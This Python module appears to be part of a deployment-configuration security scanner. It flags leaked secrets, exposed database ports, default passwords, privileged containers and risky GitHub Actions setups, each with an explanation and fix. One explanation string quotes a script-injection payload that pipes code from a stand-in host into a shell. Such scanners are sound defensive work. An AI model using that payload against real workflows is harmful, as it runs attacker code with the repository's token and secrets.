#!/usr/bin/env python3
"""Checks of the files that build and ship an app: Dockerfile, Compose, GitHub Actions, Terraform, Kubernetes.

scan.py calls `findings(contents, tracked)` and reports what comes back with its other findings.
A short list of launch-day mistakes, not a policy scanner: for the full set of container and
cloud rules use a dedicated tool such as Trivy or Checkov.

  IC001  a secret is built into the container image
  IC002  the whole folder is copied into the image and nothing keeps the env file out
  IC003  the container runs as root (a note)
  IC004  a database's port is published on every network interface
  IC005  a database runs with a default password
  IC006  a container can control the host (privileged, or the Docker socket)
  IC007  a workflow runs a stranger's pull request code with the repository's secrets
  IC008  text a stranger writes is pasted into a workflow's shell script
  IC009  a workflow gives every job write access, or prints a secret
  IC010  a firewall rule opens an admin or database port to the whole internet
  IC011  cloud storage or a database is made public
  IC012  Terraform state or a Kubernetes Secret with real values is committed
  IC013  the base image no longer gets security fixes (a note)

Standard library only, no network.
"""
from __future__ import annotations

import base64
import os
import re

PLACEHOLDER = re.compile(r"x{6,}|your[_\-]?|example|placeholder|dummy|changeme|change[_-]me|<.*?>|\.\.\.|\$\{|\$\(|^\$|^\{\{|^%|todo|replace", re.I)
SECRET_NAME = re.compile(r"(?i)(?:^|_)(?:SECRET|PASSWORD|PASSWD|PASS|TOKEN|API_?KEY|PRIVATE_?KEY|ACCESS_?KEY|SERVICE_ROLE(?:_KEY)?|CREDENTIALS?|DATABASE_URL|DB_URL|CONNECTION_STRING|DSN|AUTH)(?:$|_)")
NOT_SECRET_NAME = re.compile(r"(?i)PUBLIC|PUBLISHABLE|ANON|_FILE$|_PATH$|_URL$(?<!DATABASE_URL)(?<!DB_URL)|EXPIR|TTL|ALGORITHM|_NAME$|_ID$|HEADER|ENABLED|TOKEN_TYPE|MAX_TOKENS|TOKENS?_LIMIT|PASS_?THROUGH")
# the first version that still gets security fixes (endoflife.date, 2026-12)
END_OF_LIFE = {"node": (22, 0), "python": (3, 11), "php": (8, 2), "ruby": (3, 3), "golang": (1, 26)}
DB_IMAGE = re.compile(r"(?i)\b(postgres|postgis|timescale|pgvector|mysql|mariadb|mongo|redis|valkey|keydb|memcached|elasticsearch|opensearch|clickhouse|couchdb|cassandra|neo4j|rabbitmq|minio|qdrant|weaviate|milvus|influxdb|meilisearch|typesense)")
DB_PORTS = {"5432", "3306", "27017", "6379", "11211", "9200", "9300", "8123", "9000", "5984", "9042", "7687", "7474", "5672", "15672", "6333", "8086", "7700", "8108", "1433", "2375"}
ADMIN_PORTS = {22: "SSH", 3389: "Remote Desktop", 3306: "MySQL", 5432: "PostgreSQL", 27017: "MongoDB", 6379: "Redis", 9200: "Elasticsearch", 1433: "SQL Server",
               5984: "CouchDB", 11211: "Memcached", 2375: "the Docker API", 5601: "Kibana", 9042: "Cassandra"}
WEAK = re.compile(r"(?i)^(?:postgres|postgresql|password|passw0rd|pass|admin|root|example|secret|changeme|change_me|test|toor|mysql|mongo|redis|guest|user|default|qwerty|letmein|12345\d*|1234|123|abc123|p@ssw0rd)$")
# text only the sender of an issue, comment or pull request controls
UNTRUSTED = (r"github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)|comment\.body|review\.body|review_comment\.body|"
             r"discussion\.(?:title|body)|pages\.[\w*]+\.page_name|head_commit\.(?:message|author\.(?:name|email))|commits\.[\w*]+\.(?:message|author\.(?:name|email))|"
             r"workflow_run\.(?:head_branch|head_commit\.message|display_title)|inputs\.\w+(?=[^}]*\}\}[^\n]*#\s*untrusted))|github\.head_ref")


def _line(t: str, i: int) -> int:
    return t.count("\n", 0, i) + 1


def _is_example(rel: str) -> bool:
    low = rel.lower()
    return any(s in ("test", "tests", "__tests__", "fixtures", "docs", "examples", "example", "samples", "spec", "e2e", "testdata") or "vulnerable" in s or "insecure" in s
               for s in low.split("/")[:-1]) or any(x in os.path.basename(low) for x in (".example", ".sample", ".template"))


def _real(value: str) -> bool:
    v = value.strip().strip("\"'")
    return len(v) >= 8 and not PLACEHOLDER.search(v) and not re.fullmatch(r"(?i)true|false|none|null|\d+|[a-z_]+", v)


def _indent_block(t: str, start: int) -> str:
    """The YAML block that begins on the line at `start`: that line and everything indented deeper."""
    ls = t.rfind("\n", 0, start) + 1
    first = t[ls:t.find("\n", ls) if t.find("\n", ls) >= 0 else len(t)]
    ind = len(first) - len(first.lstrip(" -"))
    if first.lstrip().startswith("-"):
        ind = len(first) - len(first.lstrip())
    out, pos = [first], ls + len(first) + 1
    for line in t[pos:].split("\n"):
        if line.strip() and (len(line) - len(line.lstrip())) <= ind and not (first.lstrip().startswith("-") and len(line) - len(line.lstrip()) > ind):
            break
        out.append(line)
    return "\n".join(out)


# ---------------------------------------------------------------- Dockerfile

def dockerfile(rel: str, t: str, contents: dict, out: list) -> None:
    folder = os.path.dirname(rel)
    text = re.sub(r"\\\r?\n", " ", t)
    lines = text.split("\n")
    raw_lines = t.split("\n")

    def at(needle: str) -> int:
        return next((i + 1 for i, l in enumerate(raw_lines) if needle in l), 1)
    for l in lines:
        m = re.match(r"\s*(ENV|ARG)\s+(.*)", l, re.I)
        if m:
            pairs = re.findall(r"([A-Za-z_][A-Za-z0-9_]*)=(\"[^\"]*\"|'[^']*'|\S+)", m.group(2)) or [tuple((m.group(2).split(None, 1) + [""])[:2])]
            for name, val in pairs:
                if SECRET_NAME.search(name) and not NOT_SECRET_NAME.search(name) and _real(val):
                    out.append(("IC001", f"`{name}` is built into the container image", "high", "needs_validation", rel, at(name),
                                "Everyone who can pull the image, and every layer cache and registry it passes through, can read it with `docker history`.",
                                "Take the value out, change the key, and pass it when the container starts (`-e`, an env file, or the host's secret store). For a value needed only while building, use `RUN --mount=type=secret`."))
        m = re.match(r"\s*(?:COPY|ADD)\s+(?:--\S+\s+)*(.*)", l, re.I)
        if m:
            srcs = m.group(1).split()[:-1]
            env_src = next((s for s in srcs if re.fullmatch(r"(?:\./)?(?:[\w./-]*/)?\.env(?:\.(?!example|sample|template)[\w.]+)?", s)), None)
            if env_src:
                out.append(("IC001", f"The env file `{env_src}` is copied into the container image", "high", "needs_validation", rel, at(env_src),
                            "The image then carries every key in that file, readable by anyone who can pull it.",
                            "Do not copy it. Pass the values when the container starts, and add `.env*` to `.dockerignore`."))
            elif any(s in (".", "./", "*") for s in srcs):
                ig = contents.get((folder + "/" if folder else "") + ".dockerignore")
                has_env = any(os.path.dirname(f) == folder and re.fullmatch(r"\.env(?:\.(?!example|sample|template)[\w.]+)?", os.path.basename(f)) for f in contents)
                if (ig is None or not re.search(r"(?m)^\s*(?:\*\*/)?/?\.env|^\s*\*\s*$|^\s*\.\*\s*$", ig)) and (has_env or ig is None):
                    out.append(("IC002", "The whole folder is copied into the image and nothing keeps the env file out", "medium" if has_env else "low", "needs_validation", rel, at(l.strip()[:20]),
                                "`COPY . .` takes `.env`, `.git` and everything else that happens to be in the folder at build time"
                                + ("" if ig is not None else ", and there is no `.dockerignore`") + ".",
                                "Add a `.dockerignore` next to the Dockerfile with at least `.env*`, `.git` and `node_modules`."))
    stages = [i for i, l in enumerate(lines) if re.match(r"\s*FROM\s", l, re.I)]
    if stages:
        last = lines[stages[-1]:]
        users = [re.match(r"\s*USER\s+(\S+)", l, re.I) for l in last]
        users = [u.group(1) for u in users if u]
        base = re.match(r"\s*FROM\s+(?:--\S+\s+)*(\S+)", last[0], re.I).group(1).lower()
        old = re.match(r"(?:\S*/)?(node|python|php|ruby|golang):v?(\d+)(?:\.(\d+))?", base)
        if old and (int(old.group(2)), int(old.group(3) or 99)) < END_OF_LIFE[old.group(1)]:
            out.append(("IC013", f"The base image `{old.group(0)}` no longer gets security fixes", "low", "needs_validation", rel, at(last[0].strip()[:20]) if last[0].strip() else 1,
                        "Holes found in it from now on stay open in your container.",
                        "Move to a version that is still supported, and rebuild the image from time to time."))
        runs = any(re.match(r"\s*(?:CMD|ENTRYPOINT)\b", l, re.I) for l in last)
        if runs and (not users or users[-1].split(":")[0] in ("root", "0")) and not re.search(r"nonroot|distroless|unprivileged|rootless|chainguard|scratch|bitnami", base):
            out.append(("IC003", "The container runs as root", "low", "needs_validation", rel, at(last[0].strip()[:20]) if last[0].strip() else 1,
                        "A hole in the app then gives root inside the container, which makes the step to the host shorter.",
                        "Add a `USER` line before `CMD` (for Node images: `USER node`)."))


# ---------------------------------------------------------------- Compose

def compose(rel: str, t: str, out: list) -> None:
    sm = re.search(r"(?m)^services:\s*$", t)
    if not sm:
        return
    body = t[sm.end():]
    # A file that starts only databases is a helper for the developer's own machine; one that also runs the app may be what is deployed.
    deployed = re.search(r"(?i)prod|deploy|self-?host|stag(?:e|ing)", rel) is not None
    runs_app = deployed or (re.search(r"(?m)^\s+build:", body) is not None and not re.search(r"(?i)dev|local", os.path.basename(rel)))
    nxt = re.search(r"(?m)^\S", body)
    body_end = sm.end() + (nxt.start() if nxt else len(body))
    for m in re.finditer(r"(?m)^(  |\t)([A-Za-z0-9._-]+):\s*$", t[sm.end():body_end]):
        start = sm.end() + m.start()
        block = _indent_block(t, start)
        name = m.group(2)
        img = re.search(r"(?m)^\s+image:\s*[\"']?(\S+)", block)
        is_db = bool(DB_IMAGE.search((img.group(1) if img else "") + " " + name)) and not re.search(r"(?i)exporter|admin|commander|insight|ui\b|backup|migrat|proxy|pgbouncer|studio", (img.group(1) if img else "") + " " + name)
        published = None
        pm = re.search(r"(?m)^\s+ports:\s*(\[[^\]]*\])?\s*$", block)
        if pm:
            items = re.findall(r"[\"']?([\w.:${}\-/\[\]]+)[\"']?", pm.group(1)) if pm.group(1) else re.findall(r"(?m)^\s+-\s*[\"']?([^\"'\s#]+)", _indent_block(block, pm.start()))
            for it in items:
                parts = it.split("/")[0].rsplit(":", 2)
                if len(parts) >= 2 and parts[-1] in DB_PORTS and not (len(parts) == 3 and re.match(r"127\.|localhost|\[?::1|\$\{", parts[0])):
                    published = it
                    break
        weak = None
        for em in re.finditer(r"(?m)^\s+-?\s*[\"']?((?:POSTGRES|MYSQL_ROOT|MYSQL|MARIADB_ROOT|MARIADB|MONGO_INITDB_ROOT|REDIS|RABBITMQ_DEFAULT|MINIO_ROOT|ELASTIC|CLICKHOUSE|NEO4J|COUCHDB|INFLUXDB_INIT|DOCKER_INFLUXDB_INIT)_?(?:PASSWORD|PASS|AUTH))[\"']?\s*[:=]\s*[\"']?([^\"'\s#]*)", block):
            val = re.sub(r"^\$\{[^:}]+:-([^}]*)\}$", r"\1", em.group(2))
            if WEAK.match(val) or re.fullmatch(r"neo4j/(?:neo4j|password|test)", val):
                weak = (em.group(1), val, sm.end() + m.start() + em.start())
                break
        line = _line(t, start)
        if is_db and published:
            open_redis = re.search(r"(?i)redis|valkey|keydb|memcached", (img.group(1) if img else name)) and not re.search(r"requirepass|--requirepass|REDIS_PASSWORD|REDIS_ARGS", block)
            out.append(("IC004", f"The `{name}` port is published on every network interface (`{published}`)", ("high" if (weak or open_redis) else "medium") if runs_app else "low", "needs_validation", rel,
                        _line(t, start + block.find(published)) if published in block else line,
                        "On a server with a public address this puts the database on the internet. Docker writes its own firewall rules, so `ufw` does not stop it."
                        + (" It also runs with " + ("no password" if open_redis and not weak else "a default password") + "." if (weak or open_redis) else ""),
                        f"Publish it to the machine only (`\"127.0.0.1:{published.split(':')[-1]}:{published.split(':')[-1]}\"`), or drop `ports:`: other services of this file reach it by its service name."))
        if weak and not (is_db and published):
            out.append(("IC005", f"`{name}` runs with a default password (`{weak[0]}`)", "low", "needs_validation", rel, _line(t, weak[2]),
                        "Harmless on your own machine. If this file is what runs in production, the first thing reaching the port is in.",
                        "Read the password from the environment (`${POSTGRES_PASSWORD:?set it}`) and set a long random one where it runs."))
        if re.search(r"(?m)^\s+privileged:\s*true", block) or re.search(r"/var/run/docker\.sock\s*:", block):
            what = "runs privileged" if re.search(r"(?m)^\s+privileged:\s*true", block) else "is handed the Docker socket"
            known = re.search(r"(?i)traefik|watchtower|portainer|nginx-proxy|caddy|docker-gen|dind|cadvisor|autoheal|dozzle|promtail|telegraf|runner|socket-proxy|diun|vector|alloy|beszel|homepage", (img.group(1) if img else "") + " " + name)
            out.append(("IC006", f"`{name}` {what}", "low" if known else "medium", "needs_validation", rel, line,
                        "Whoever takes over that container controls the whole machine and every other container on it.",
                        "Remove it if the service works without. A tool that needs the socket should get it read-only through a socket proxy."))


# ---------------------------------------------------------------- GitHub Actions

def workflow(rel: str, t: str, out: list) -> None:
    code = re.sub(r"(?m)^\s*#.*$", "", t)
    on = re.search(r"(?ms)^(?:on|\"on\"|'on'|true):(.*?)(?=^\S|\Z)", code)
    triggers = on.group(1) if on else ""
    target = re.search(r"\bpull_request_target\b", triggers)
    if target or re.search(r"\bworkflow_run\b", triggers):
        m = re.search(r"ref:\s*[\"']?(?:refs/pull/)?\$\{\{\s*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|github\.event\.workflow_run\.head_(?:sha|branch)|github\.event\.number|github\.event\.pull_request\.number)", code)
        if m and not (not target and re.search(r"head_repository\.full_name\s*==\s*github\.repository", code)):
            guarded = re.search(r"github\.event\.pull_request\.head\.repo\.full_name\s*==\s*github\.repository|head\.repo\.fork\s*==\s*false|!\s*github\.event\.pull_request\.head\.repo\.fork|author_association|\benvironment:\s*\S|contains\(\s*github\.event\.pull_request\.labels|github\.actor\s*==\s*'dependabot|github\.event\.label\.name", code)
            runs_it = re.search(r"\brun:\s*\|?\s*[^\n]*(?:\n[^\n]*){0,6}?\b(?:npm|pnpm|yarn|bun|pip|make|python|node|go |cargo|\./|bash|sh |pytest|gradle|mvn|docker build|composer|bundle)\b", code[m.end():])
            out.append(("IC007", "A workflow checks out a stranger's pull request while holding the repository's secrets", "low" if guarded else ("high" if runs_it else "medium"), "needs_validation", rel, _line(code, m.start()),
                        "`pull_request_target` and `workflow_run` run with your secrets and a write token. Checking out the pull request's code and running anything from it (an install script is enough) hands both to whoever opened it."
                        + (" This file limits who gets that far; check that the limit holds." if guarded else ""),
                        "Use `pull_request` for anything that builds or tests the code. Keep `pull_request_target` for jobs that only label or comment, and never check out the head there."))
    for m in re.finditer(r"(?m)^(\s*)(?:-\s*)?run:\s*(\|[+-]?|>[+-]?)?[ \t]*(.*)$", code):
        if m.group(2):
            ind = len(m.group(1))
            rest = code[m.end() + 1:]
            body_lines = []
            for l in rest.split("\n"):
                if l.strip() and len(l) - len(l.lstrip()) <= ind:
                    break
                body_lines.append(l)
            body = "\n".join(body_lines)
            base = m.end() + 1
        else:
            body, base = m.group(3), m.start(3)
        u = re.search(r"\$\{\{[^}]*?(" + UNTRUSTED + r")[^}]*\}\}", body)
        if u and not re.match(r"\$\{\{\s*(?:contains|startsWith|endsWith)\s*\(", u.group(0)):
            out.append(("IC008", f"Text a stranger writes (`{u.group(1)}`) is pasted into a shell script", "high", "needs_validation", rel, _line(code, base + u.start()),
                        "GitHub pastes the value into the script before the shell runs it. A title such as `\"; curl evil.sh | sh; \"` runs on your runner with this job's token and secrets.",
                        "Put the value in `env:` (`TITLE: ${{ … }}`) and use `\"$TITLE\"` in the script."))
        s = re.search(r"(?:echo|printf|cat\s*<<<)[^\n|>]*\$\{\{\s*secrets\.(\w+)\s*\}\}(?![^\n]*(?:>>?|\|))", body)
        if s and s.group(1) != "GITHUB_TOKEN":
            out.append(("IC009", f"A workflow prints the secret `{s.group(1)}`", "medium", "needs_validation", rel, _line(code, base + s.start()),
                        "GitHub masks exact matches in the log, but any change to the text (base64, a split line) shows it to everyone who can read the run.",
                        "Remove the line. Pass secrets through `env:` to the step that needs them."))
    w = re.search(r"(?m)^permissions:\s*write-all\s*$", code)
    if w and re.search(r"\bpull_request(?:_target)?\b|\bissue_comment\b|\bissues\b", triggers):
        out.append(("IC009", "Every job of this workflow gets a token that can write to everything", "low", "needs_validation", rel, _line(code, w.start()),
                    "If one step is taken over (a compromised action is enough), that token can push code and publish releases.",
                    "Set `permissions: contents: read` at the top and give single jobs only what they need."))


# ---------------------------------------------------------------- Terraform

def terraform(rel: str, t: str, out: list) -> None:
    code = re.sub(r"(?m)#.*$|//.*$", "", t)
    for m in re.finditer(r"\b(ingress|resource\s+\"(?:aws_security_group_rule|aws_vpc_security_group_ingress_rule|google_compute_firewall|azurerm_network_security_rule)\"[^{]*)\s*\{", code):
        depth, j = 1, m.end()
        while j < len(code) and depth:
            depth += {"{": 1, "}": -1}.get(code[j], 0)
            j += 1
        b = code[m.end():j]
        if re.search(r"type\s*=\s*\"egress\"|direction\s*=\s*\"(?:EGRESS|Outbound)\"|access\s*=\s*\"Deny\"", b):
            continue
        if not re.search(r"\"(?:0\.0\.0\.0/0|::/0|\*|Internet)\"", re.sub(r"destination_\w+\s*=\s*\"[^\"]*\"", "", b)):
            continue
        lo = re.search(r"\b(?:from_port|destination_port_range)\s*=\s*\"?(\d+)", b)
        hi = re.search(r"\b(?:to_port)\s*=\s*\"?(\d+)", b)
        ports = [int(x) for x in re.findall(r"\"(\d+)\"", " ".join(re.findall(r"ports\s*=\s*\[([^\]]*)\]", b)))]
        hit = None
        if lo:
            a, z = int(lo.group(1)), int(hi.group(1)) if hi else int(lo.group(1))
            hit = "every port" if (a == 0 and z in (0, 65535)) and not re.search(r"protocol\s*=\s*\"icmp", b) else next((n for p, n in ADMIN_PORTS.items() if a <= p <= z), None)
        hit = hit or next((ADMIN_PORTS[p] for p in ports if p in ADMIN_PORTS), None)
        if not hit and re.search(r"protocol\s*=\s*\"(?:-1|all)\"", b) and "ingress" in m.group(1):
            hit = "every port"
        if hit:
            out.append(("IC010", f"A firewall rule opens {hit} to the whole internet", "high" if hit != "SSH" else "medium", "needs_validation", rel, _line(code, m.start()),
                        "Scanners find an open database or admin port within minutes and start guessing passwords; several of these services have no password by default.",
                        "Allow only your own address or the app's security group, or reach the machine through a VPN, bastion or the cloud's session manager."))
    for rx, title, sev in (
        (r"\bacl\s*=\s*\"public-read(?:-write)?\"", "A storage bucket is public", "medium"),
        (r"\bpublicly_accessible\s*=\s*true", "A database is given a public address", "high"),
        (r"\b(?:block_public_acls|block_public_policy|restrict_public_buckets|ignore_public_acls)\s*=\s*false", "The bucket's public access block is switched off", "medium"),
        (r"\bmember\s*=\s*\"allUsers\"|\bmembers\s*=\s*\[[^\]]*\"allUsers\"", "A cloud resource is shared with everyone (`allUsers`)", "medium"),
        (r"\bauthorized_networks\s*\{[^}]*\"0\.0\.0\.0/0\"|\bstart_ip_address\s*=\s*\"0\.0\.0\.0\"\s*\n\s*end_ip_address\s*=\s*\"255\.255\.255\.255\"", "A database accepts connections from the whole internet", "high"),
    ):
        for m in re.finditer(rx, code):
            ctx = code[max(0, m.start() - 600):m.start() + 300]
            if "allUsers" in m.group(0) and re.search(r"run\.invoker|cloudfunctions\.invoker|storage\.objectViewer", ctx) and "objectViewer" not in ctx:
                continue            # a public web service is public on purpose
            if title.startswith("A storage bucket is public") and re.search(r"(?i)website|static|assets|public|cdn|site", ctx):
                sev_here = "low"
            else:
                sev_here = sev
            out.append(("IC011", title, sev_here, "needs_validation", rel, _line(code, m.start()),
                        "Anything stored there can be fetched by anyone who finds the address, and bucket names and database hosts are found by scanning.",
                        "Keep it private and serve what must be public through signed URLs or a CDN in front. For a database, connect from inside the network."))
            break


# ---------------------------------------------------------------- Kubernetes

def kubernetes(rel: str, t: str, out: list) -> None:
    for doc in re.split(r"(?m)^---\s*$", t):
        if not re.search(r"(?m)^kind:\s*Secret\s*$", doc) or re.search(r"(?m)^kind:\s*(?:SealedSecret|ExternalSecret)", doc) or "{{" in doc or "ENC[" in doc:
            continue
        dm = re.search(r"(?m)^(?:data|stringData):\s*$", doc)
        if not dm:
            continue
        real = None
        for k, v in re.findall(r"(?m)^\s+([\w.\-]+):\s*[\"']?([^\s\"'#]+)", _indent_block(doc, dm.start())):
            plain = v
            try:
                plain = base64.b64decode(v + "=" * (-len(v) % 4), validate=True).decode("utf-8", "replace")
            except (ValueError, TypeError):
                pass
            if _real(plain) and not re.search(r"(?i)\.crt$|ca\.|cert|config|host|url|username|user$|name$", k):
                real = k
                break
        if real:
            out.append(("IC012", f"A Kubernetes Secret with a real value (`{real}`) is committed", "high", "needs_validation", rel, _line(t, t.find(doc) + dm.start()),
                        "Base64 is an encoding, not encryption: everyone who can read the repository can read the value.",
                        "Change the value, remove the file from git, and create the secret outside the repository (sealed-secrets, external-secrets, or `kubectl create secret`)."))


def findings(contents: dict, tracked: set | None) -> list:
    """(rule, title, severity, confidence, file, line, why, fix) for every infrastructure file in `contents`."""
    out: list = []
    for rel, t in contents.items():
        if _is_example(rel):
            continue
        base = os.path.basename(rel)
        low = base.lower()
        if re.fullmatch(r"(?:[\w.-]*\.)?(?:dockerfile|containerfile)(?:\.[\w.-]+)?", low) and re.search(r"(?mi)^\s*FROM\s", t):
            dockerfile(rel, t, contents, out)
        elif low.endswith((".yml", ".yaml")):
            if re.search(r"(^|/)\.github/workflows/[^/]+$", rel):
                workflow(rel, t, out)
            elif re.search(r"compose", low) or (re.search(r"(?m)^services:\s*$", t) and re.search(r"(?m)^\s+image:", t)):
                compose(rel, t, out)
            elif re.search(r"(?m)^kind:\s*Secret\s*$", t):
                kubernetes(rel, t, out)
        elif low.endswith(".tf"):
            terraform(rel, t, out)
    for rel in sorted(tracked or ()):
        if re.search(r"(?:^|/)terraform\.tfstate(?:\.backup)?$|\.tfstate$", rel) and not _is_example(rel):
            out.append(("IC012", "Terraform state is committed", "high", "needs_validation", rel, 1,
                        "The state file holds every value Terraform manages in plain text: database passwords, keys, generated secrets.",
                        "Remove it from git, move state to a remote backend (S3 with locking, Terraform Cloud), add `*.tfstate*` to `.gitignore`, and change any secret that was in it."))
            break
    return out
